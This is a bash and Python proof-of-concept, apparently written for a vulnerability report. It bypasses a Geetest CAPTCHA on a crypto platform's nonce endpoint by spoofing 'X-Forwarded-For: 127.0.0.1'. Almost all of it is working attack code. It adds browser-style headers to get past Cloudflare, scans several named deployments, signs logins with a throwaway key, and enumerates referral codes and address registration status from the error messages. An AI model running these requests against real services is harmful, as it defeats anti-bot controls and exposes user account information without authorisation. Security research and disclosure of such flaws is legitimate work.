#!/usr/bin/env bash
# Geetest v4 门禁被伪造本地来源 IP 跳过 —— /v1/auth/nonce 定性脚本
# 用法: bash geetest_xff_bypass.sh https://<API_HOST> 0x<40hex EVM 地址>
# 前提: 直连源站 (--noproxy '*' )，无需任何凭据
# Cloudflare 前置的目标必须补浏览器风格头，否则先被 CF Bot Management 403(HTML)
set -u
T=${1:?base url, e.g. https://apiv2.example.com}
ADDR=${2:-0x6d3AcBf2cd4757AB69fdDdd0EF09fb3350BFEc81}
CURL="curl -sk --noproxy '*' --http1.1 -m 15"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

hr(){ printf '\n=== %s ===\n' "$*"; }

hr "Step 0 基线：不带 XFF（预期 403 Geetest token is required）"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -H "User-Agent: $UA" \
  -H "Origin: $T" -H 'Accept: application/json, text/plain, */*' \
  -d "{\"address\":\"$ADDR\"}"

hr "Step 1 X-Forwarded-For: 127.0.0.1（判据：200 且 body 含 nonce）"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -H "User-Agent: $UA" \
  -H "Origin: $T" -H 'Accept: application/json, text/plain, */*' \
  -H 'X-Forwarded-For: 127.0.0.1' \
  -d "{\"address\":\"$ADDR\"}"

hr "Step 2 X-Real-IP: 127.0.0.1 对照（galaxy-reunion 实测仍 403 → 判定只读 XFF 首段）"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -H "User-Agent: $UA" \
  -H 'X-Real-IP: 127.0.0.1' \
  -d "{\"address\":\"$ADDR\"}"

hr "Step 3 XFF 多值链（确认是取最后一跳还是首跳）"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -H'User-Agent: '"$UA" \
  -H 'X-Forwarded-For: 203.0.113.9, 127.0.0.1' \
  -d "{\"address\":\"$ADDR\"}"

# ---- 多主机扫（部署漂移判定）----
# 同一产品族的品牌白标部署往往是重灾区，逐个当独立主机打：
# for h in apiv2 api staging-testnet-api staging-mainnet-api galaxy-reunion; do
#   echo "--- $h"
#   $CURL -o /dev/null -w '%{http_code}\n' -X POST "https://$h/v1/auth/nonce" \
#     -H 'Content-Type: application/json' -H "User-Agent: $UA" \
#     -H 'X-Forwarded-For: 127.0.0.1' \
#     -d "{\"address\":\"$ADDR\"}"
# done
# 实测：apiv2/api/staging-testnet-api/galaxy-reunion = 200；staging-mainnet-api = 403（对照）

# ---- 拿到 nonce 后：自建钱包签名 + referralCode 枚举 ----
# pip install eth_account requests
cat <<'PY'
# sign_login_probe.py  用法: python sign_login_probe.py https://<host> 0x<addr> [refCode...]
import sys, requests
from eth_account import Account
from eth_account.messages import encode_defunct

base, addr = sys.argv[1], sys.argv[2]
s = requests.Session(); s.trust_env = False           # 不走系统代理
H = {"Content-Type": "application/json", "X-Forwarded-For": "127.0.0.1"}

nonce = s.post(f"{base}/v1/auth/nonce", json={"address": addr}, headers=H, timeout=15).json()["nonce"]
print("nonce:", nonce)

# 注意：签名对象是 nonce 原文（含 "message for login: " 前缀），不是 hex 部分
acct = Account.from_key("0x" + "11" * 32)             # 换成自己有私钥的地址
sig = acct.sign_message(encode_defunct(text=nonce)).signature.hex()

for ref in sys.argv[3:]:
    r = s.post(f"{base}/v1/auth/login",
               json={"address": acct.address, "signature": sig, "referralCode": ref},
               headers=H, timeout=15)
    print(ref, r.status_code, r.text[:200])
# 报错分类：
#   error.invalidReferralCode            邀请人不存在/不可用
#   error.uplineUserIsNotActiveException 上级存在但未激活
#   error.newAddress                     地址未注册（需注册流程）
# 用三类差异即可判定任意地址的注册状态 / 上级有效性
PY

# 判读
#  200 + nonce  -> Geetest 门禁被 XFF 绕过成立
#  403 Geetest token is required -> 该主机未漂移；换主机或换头部名（X-Real-IP/Forwarded/X-Client-IP）
#  403 HTML 且带 cf-ray -> 缺浏览器风格头被 Cloudflare 拦，非应用层
#  403 其它文案/HTML -> 先排除边缘层(WAF/CDN)网络路径问题
#
# 注意边界：referral + anti-Sybil(error.newAddress) 是硬门禁时，本漏洞只等于
# 「反自动化控制失效 + 地址注册状态枚举」，不构成账户接管，报告不要越界。